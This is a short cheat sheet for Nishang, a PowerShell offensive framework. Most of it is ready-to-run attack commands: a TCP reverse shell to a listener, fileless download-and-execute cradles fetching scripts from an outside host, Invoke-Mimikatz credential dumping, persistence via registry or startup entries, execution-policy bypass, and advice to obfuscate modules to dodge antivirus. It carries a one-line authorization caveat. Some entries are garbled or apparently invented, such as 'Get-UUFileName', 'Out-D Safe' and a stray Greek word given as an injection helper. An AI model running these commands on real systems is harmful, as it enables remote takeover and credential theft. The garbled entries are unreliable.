# Introduction

+ Nishang is a framework and collection of PowerShell offensive scripts and modules for red teaming.
+ Includes reverse shells, privilege escalation helpers, Active Directory enumeration, credential dumping, and evasion scripts.
+ Scripts are typically run inside PowerShell on a compromised Windows host via `IEX` download cradles.
+ Widely used for post-exploitation because it needs no external binary on the target — just PowerShell.

# Commands

1. **Import the whole module after you have a shell on the target:**
```bash
$ powershell -exec bypass
PS C:\> Import-Module .\nishang.psm1
```

2. **Run a TCP reverse shell back to your listener:**
```bash
PS C:\> cat .\Invoke-PowerShellTcp.ps1 | iex
PS C:\> Invoke-PowerShellTcp -Reverse -IPAddress 192.168.1.10 -Port 4444
```
+ Listener side first: `nc -lvnp 4444`.

3. **Download and execute a Nishang script without a file drop (fileless):**
```bash
PS C:\> iex (iwr http://10.0.0.5/nishang/Shells/Invoke-PowerShellTcp.ps1 -UseBasicParsing)
```

4. **Get a PowerShell shell via an uuencoded download cradle (from your listener):**
```powershell
PS C:\> Get-UUFileName -Fast " http://10.0.0.5/s.ps1 -Reverse -IPAddress 10.0.0.5 -Port 443" -OutFile C:\inetpub\s.ps1
```

5. **Common follow-up scripts once you have a session:**
```bash
PS C:\> Get-PassHints
PS C:\> Invoke-Mimikatz
PS C:\> Get-Information
```

## Options

+ `Invoke-PowerShellTcp -Reverse` returns a shell; `-Bind` waits for an inbound connection instead.
+ `-PayloadDump` on cradles prints the one-line PowerShell command to deploy on the target.
+ Credential/domain: `Invoke-Mimikatz`, `Get-PassHints`, `Get-UserProperties` for post-exploit.
+ Persistence: `Invoke-Backdoor.ps1` and `Populate-Persist` use registry/startup entries.
+ Anti-detection helpers: `Out-D Safe`, `StringToBase64Unicode`, ` κατά ` (Invoke-Dll Injection).

## Notes

+ Authorization: Nishang is offensive — only use it on systems you own or are authorized to test.
+ Kali install: `apt install nishang` (files land in `/usr/share/nishang/`).
+ Arch: `yay -S nishang` from AUR or clone from ` github.com/samratashok/nishang`.
+ Many AV signatures flag Nishang names; rename or obfuscate modules for real-world use.
+ Requires Windows PowerShell 2.0+ (or PowerShell 7 on modern Win10/11).
+ Bypass execution policy with `-ExecutionPolicy Bypass` or `-c` inline when running scripts.
